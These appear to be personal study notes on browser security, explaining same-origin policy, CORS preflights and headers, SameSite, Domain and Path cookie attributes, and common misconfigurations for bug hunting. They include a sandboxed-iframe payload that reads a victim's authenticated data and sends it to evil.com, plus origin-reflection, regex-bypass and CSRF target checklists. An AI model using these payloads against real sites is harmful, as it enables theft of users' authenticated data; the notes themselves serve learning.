video : https://www.youtube.com/watch?v=b1NOCHm4t_s

Same origin is a tuple (scheme, host, port) if they match other its considered same origin.

in cross origin certain request can be sent (called simple request) :
![Pasted image 20260604090843](../../Files/Attachments/Pasted%20image%2020260604090843.png)

same for receiving the data things that can be embedded into the html of the website are allowed:
![Pasted image 20260604091310](../../Files/Attachments/Pasted%20image%2020260604091310.png)

---

### CORS — Cross-Origin Resource Sharing
First, note the shift in terminology: we're now talking about **origin**, not **site**.

|Concept|Based on|
|---|---|
|Same-site|eTLD+1|
|Same-origin|scheme + host + port (all three must match)|

`https://api.bank.com` and `https://bank.com` are **same-site** but **cross-origin**. CORS operates at the origin level — stricter boundary.
### The problem CORS solves
Browsers enforce the **Same-Origin Policy (SOP)** — JS on `evil.com` cannot read responses from `bank.com`. But legitimate cross-origin requests exist: your frontend on `app.com` needs to call your API on `api.app.com`.

CORS is the mechanism that lets a **server explicitly opt-in** to allowing specific cross-origin access.
### How it works

#### Simple requests
For basic GET/POST with standard headers, the browser just sends the request and checks the response headers:
```
# Browser sends:
Origin: https://evil.com

# Server responds:
Access-Control-Allow-Origin: https://myapp.com
```

If the `Origin` in the request doesn't match what the server allows, the browser **blocks JS from reading the response**. The request still went through — CORS doesn't block the request, it blocks the **read**.

This is a critical distinction — more on this below.
#### Preflight requests
For "non-simple" requests (PUT/DELETE, custom headers, JSON content-type), the browser first sends an `OPTIONS` preflight:
```http
OPTIONS /api/data HTTP/1.1
Origin: https://frontend.com
Access-Control-Request-Method: DELETE
Access-Control-Request-Headers: Authorization
```

Server must respond with:
```http
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://frontend.com
Access-Control-Allow-Methods: GET, POST, DELETE
Access-Control-Allow-Headers: Authorization
Access-Control-Max-Age: 86400
```

If the preflight is denied, the actual request is never sent.

**204 vs 200** — the spec doesn't strictly mandate 204, it just needs to be a `2xx`. Some frameworks return `200 OK` for preflights. Both work. But `204` is semantically cleaner since there's genuinely no content to return.

**`Access-Control-Max-Age`** — this caches the preflight result for the specified seconds (86400 = 24 hours). So the browser won't send another `OPTIONS` for the same resource within that window — the actual request just goes through directly. Good to know when testing: if you're not seeing preflights, check if they're cached.
### The key headers

|Header|Set by|Purpose|
|---|---|---|
|`Access-Control-Allow-Origin`|Server|Which origins can read responses|
|`Access-Control-Allow-Methods`|Server|Allowed HTTP methods|
|`Access-Control-Allow-Headers`|Server|Allowed request headers|
|`Access-Control-Allow-Credentials`|Server|Whether cookies/auth go cross-origin|
|`Access-Control-Max-Age`|Server|How long to cache preflight result|

### `Access-Control-Allow-Credentials: true`

This is where CORS intersects with your cookie knowledge. By default, cross-origin requests do **not** include cookies. To send cookies cross-origin you need:

**Server side:**
```
Access-Control-Allow-Origin: https://trusted.com   # must be explicit, not *
Access-Control-Allow-Credentials: true
```

**Client side:**
```javascript
fetch("https://api.bank.com/data", { credentials: "include" })
```

Both sides must opt in. And when `Allow-Credentials: true` is set, the server **cannot** use wildcard `*` for `Allow-Origin` — it must name the exact origin. Browsers enforce this.

### `Access-Control-Expose-Headers`

By default, JS can only access a **safe subset** of response headers cross-origin:

- `Cache-Control`
- `Content-Language`
- `Content-Type`
- `Expires`
- `Last-Modified`
- `Pragma`

Any other header — like `X-Auth-Token`, `X-RateLimit-Remaining`, `Authorization` — is **invisible to JS** even if CORS is allowed, unless the server explicitly exposes them:

```
Access-Control-Expose-Headers: X-Auth-Token, X-Custom-Header
```

**Why it matters for bug hunting**: some apps rotate tokens or return sensitive data in custom headers. If `Expose-Headers` is overly permissive — especially combined with a wildcard or reflected `Allow-Origin` — an attacker can extract those headers cross-origin.

```
Access-Control-Expose-Headers: *   # exposes everything — risky
```

### CORS misconfigurations — the attack surface

This is where it matters for bug hunting:

**1. Reflecting the Origin header blindly**
```
# Attacker sends: Origin: https://evil.com
# Server responds: Access-Control-Allow-Origin: https://evil.com ✅
```

Server just echoes whatever origin the attacker sends. Now evil.com can make authenticated requests and read the responses.

**2. Trusting null origin**
```
Access-Control-Allow-Origin: null
```

`null` origin can be triggered from a sandboxed iframe. Attacker hosts:

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://bank.com/api/data', {credentials:'include'})
    .then(r => r.text()).then(d => fetch('https://evil.com/?steal='+d))
  </script>
">
```

**3. Weak regex on origin validation** Server tries to validate origin but uses something like:
```
allowed if origin contains "bank.com"
```

Attacker registers `evil-bank.com` or `bank.com.evil.com` → bypassed.

---

same site : we consider a same site sites that have the same Top-Level domain + 1, the top level domains like `.com`, `.github.io` etc are listed by Mozilla https://publicsuffix.org/list/public_suffix_list.dat this are the effective top level domain, the + 1 is what comes next to it for example :
![Pasted image 20260604093821](../../Files/Attachments/Pasted%20image%2020260604093821.png)

`pwn.college` and `dojo.pwn.college` are the same site using this standard.

**eTLD (effective TLD)** is whatever appears in the Public Suffix List — this includes obvious ones like `.com`, `.org`, but also multi-label entries like `github.io`, `s3.amazonaws.com`, `compute.amazonaws.com`, etc. These are called **eTLDs** precisely because they behave _like_ TLDs even if they're multi-label.

**eTLD+1** is the eTLD plus one label to the left of it. That's the _registrable domain_ — the thing you actually register with a registrar.

Your `pwn.college` / `dojo.pwn.college` example:

- eTLD: `.college`
- eTLD+1: `pwn.college`
- Both share `pwn.college` as their eTLD+1 → **same site** ✓

The `github.io` example is where it gets interesting and why the PSL matters:

- `github.io` is **in the PSL**, so it's treated as an eTLD
- `alice.github.io` and `bob.github.io` have _different_ eTLD+1s → **cross-site**
- Without the PSL, they'd look same-site (both under `github.io`), which would be a security disaster — arbitrary GitHub Pages users could set cookies on each other

modern browsers also factor in the **scheme** (http vs https). `http://pwn.college` and `https://pwn.college` are same-site by eTLD+1, but considered _schemeful cross-site_ in stricter contexts (relevant for `SameSite` cookie behavior and Fetch metadata headers). This is sometimes called **schemeful same-site**.

---

`samesite` cookie :

SameSite controls whether the browser attaches cookies to a request that was **initiated by a different site**.

The threat model is: you're on `evil.com`, and it silently fires a request to `bank.com`. Should `bank.com`'s session cookie go along with it? That's what SameSite answers.

### The three values

**`SameSite=Strict`** Cookie is **only** sent if the request originates from the same site.

- You're on `evil.com`, `<img src="bank.com/action">` → ❌ no cookie
- You click a link from `evil.com` to `bank.com` → ❌ no cookie (even top-level navigation)
- You're already on `bank.com` and click something → ✅ cookie sent

**`SameSite=Lax`** (browser default since Chrome 80) Cookie is sent on same-site requests **plus** top-level cross-site navigations via safe methods (GET).

- `<img>`, `<iframe>`, `fetch()`, `XMLHttpRequest` from `evil.com` → ❌ no cookie
- User **clicks a link** from `evil.com` to `bank.com` (GET) → ✅ cookie sent
- Cross-site POST (classic CSRF form) → ❌ no cookie

**`SameSite=None`** Cookie is sent with **all** requests regardless of origin. Must be paired with `Secure` (HTTPS only). This is the old default behavior — what made CSRF possible historically.

![Pasted image 20260604094612](../../Files/Attachments/Pasted%20image%2020260604094612.png)

### `SameSite=None` — full cross-site sending

The cookie rides along with **every** request to its origin, no matter where that request comes from. An `<img>`, `<script>`, `<iframe>`, a `fetch()`, a form POST — all of them from `evil.com` targeting `bank.com` will carry `bank.com`'s cookies.

**Requirement**: must be flagged `Secure`, meaning HTTPS only. A cookie set as `SameSite=None` without `Secure` gets **rejected** by modern browsers.

**Why it exists**: third-party use cases — ad trackers, embedded widgets, OAuth flows across domains, payment iframes. Legitimate scenarios where a third-party service genuinely needs its cookie in a cross-site context.

**Attack surface**: classic CSRF lives here. If a session cookie is `None`, a forged request from anywhere on the internet will carry it.

### `SameSite=Lax` — the nuanced default

This is the interesting one. The rule is:

> Send the cookie cross-site **only if** the request is a **top-level navigation** using a **safe method (GET)**

Breaking that down:

**Top-level navigation** means the URL bar actually changes — the user (or a `window.location` redirect) is navigating to the target site, not a subresource being loaded _within_ the current page. An `<iframe>` loading `bank.com` is NOT top-level. Clicking a link to `bank.com` IS.

**Safe method (GET)** means no POST, PUT, DELETE. The idea is GET shouldn't have side effects, so it's "safe" to send the cookie.

So the matrix looks like:

|Request type from `evil.com`|Cookie sent?|
|---|---|
|User clicks `<a href="bank.com">`|✅ Yes|
|`<img src="bank.com/api">`|❌ No|
|`<iframe src="bank.com">`|❌ No|
|`fetch("bank.com")`|❌ No|
|Cross-site form POST|❌ No|
|`window.location = "bank.com"` (GET)|✅ Yes|

**The bypass angle**: if any state-changing endpoint on the target accepts GET (bad practice but it happens), `Lax` provides zero protection. This is a real finding in bug bounties.

### `SameSite=Strict` — locked down

Cookie is **never** sent cross-site, period. Not even for top-level navigation.

Concrete consequence: you're on `evil.com`, you click a link to `bank.com/dashboard`. The browser navigates you there, but `bank.com` won't see your session cookie on that first request. You'll land on the login page even if you were already authenticated.

**Why not use it everywhere then?** UX friction. OAuth and SSO flows often rely on redirect chains across origins. `Strict` breaks "login with Google" type flows because the final redirect back to your app is a cross-site top-level GET — and the session cookie won't be there.

**Best fit**: high-sensitivity actions — admin panels, banking, anything where you never want an external site to trigger an authenticated request, even via a simple link.


- Is the cookie `None`? → Classic CSRF, fire any cross-site request
- Is the cookie `Lax`? → Can you trigger a GET that has side effects? Or exploit the 2-minute new-cookie window?
- Is the cookie `Strict`? → CSRF is essentially dead here, pivot to other vulns

---

Domain cookie attribute : Cookie is sent int the request to the specified domain and any subdomains, otherwise in unspecified it is only send to the setting host.

This is a separate attribute from `SameSite` — it controls **which hosts** within a site receive the cookie, not the cross-site sending policy.

### When `Domain` is set explicitly

```
Set-Cookie: session=abc123; Domain=bank.com
```

The cookie is sent to `bank.com` **and all its subdomains**:
- `bank.com` ✅
- `api.bank.com` ✅
- `admin.bank.com` ✅
- `anything.bank.com` ✅

The browser prepends a dot internally — it treats it as `.bank.com`.

### When `Domain` is NOT set (host-only)

The cookie is **locked to the exact host** that set it, subdomains excluded:

```
Set-Cookie: session=abc123
# set by api.bank.com
```

- `api.bank.com` ✅
- `bank.com` ❌
- `other.bank.com` ❌

This is actually **more restrictive and more secure** — the cookie is host-only.

### The security implication — subdomain attacks

This is where it gets critical for bug hunting. If a cookie is set with `Domain=bank.com`, and there's **any** XSS or subdomain takeover on any subdomain — say `legacy.bank.com` — the attacker can:

- Read the cookie from that subdomain (if no `HttpOnly`)
- Or make credentialed requests using that cookie

The broader you set `Domain=`, the larger your attack surface. A cookie set with `Domain=bank.com` is exposed to every subdomain, including ones you forgot about or that got taken over.

---

### `Path` Cookie Attribute

Controls which **URL paths** on the host the cookie is sent to.

```
Set-Cookie: session=abc123; Path=/app
```

### How it works

The cookie is only sent when the request URL matches the specified path **or any sub-path** of it:

```
Path=/app

/app          ✅
/app/         ✅
/app/dashboard ✅
/app/admin/settings ✅
/             ❌
/other        ❌
/application  ❌  (not a sub-path, just shares prefix characters)
```

The matching is **directory-based**, not string prefix — `/app` does not match `/application`.
### Default behavior

If `Path` is not set, it defaults to the path of the URL that set the cookie:

```
# Request to https://bank.com/api/login sets a cookie with no Path attr
# → Path defaults to /api
# → cookie only sent to /api and /api/*
```

Most apps set `Path=/` explicitly to send the cookie everywhere on the host.

---

## NOTES

### HTML Forms
```html
<form action="http://other-site.com/post" method="POST">
```

- **Always allowed** — no CORS check at all
- Browser sends the request, with cookies only if `SameSite` allows it
- But you **cannot read the response** in JS
- This is why CSRF works — you can trigger actions, but blind

### GET Requests (via `<img>`, `<script>`, `<iframe>`)
```html
<img src="http://other-site.com/action">
<script src="http://other-site.com/data.js">
<iframe src="http://other-site.com/page">
```

- Also **always allowed** — these are "simple" requests
- Browser sends them, with cookies only if `SameSite` allows it
- But again, JS **cannot read the response content**

### JavaScript `fetch()` / `XMLHttpRequest`
```javascript
fetch("http://other-site.com/data")  // cross-origin
```

- **CORS kicks in here**
- Server must return `Access-Control-Allow-Origin` header
- Without it → browser blocks reading the response
- `credentials: 'include'` makes it even stricter

### Why the distinction exists

|Method|Can Send|Can Read Response|
|---|---|---|
|HTML form|✓|✗|
|`<img>/<iframe>/<script>`|✓|✗|
|`fetch()` same-origin|✓|✓|
|`fetch()` cross-origin|✓|✗ (without CORS headers)|
|`fetch()` cross-origin + CORS header|✓|✓|

The browser has always allowed **sending** cross-origin requests (the web would break otherwise — CDNs, images, embeds all rely on this). What SOP protects is **reading** cross-origin responses in JS, which is where sensitive data lives.

**The XSS bypass** sidesteps all of this because the script runs _on_ the target origin — so every request it makes to that origin is same-origin, and reading responses is fully allowed.
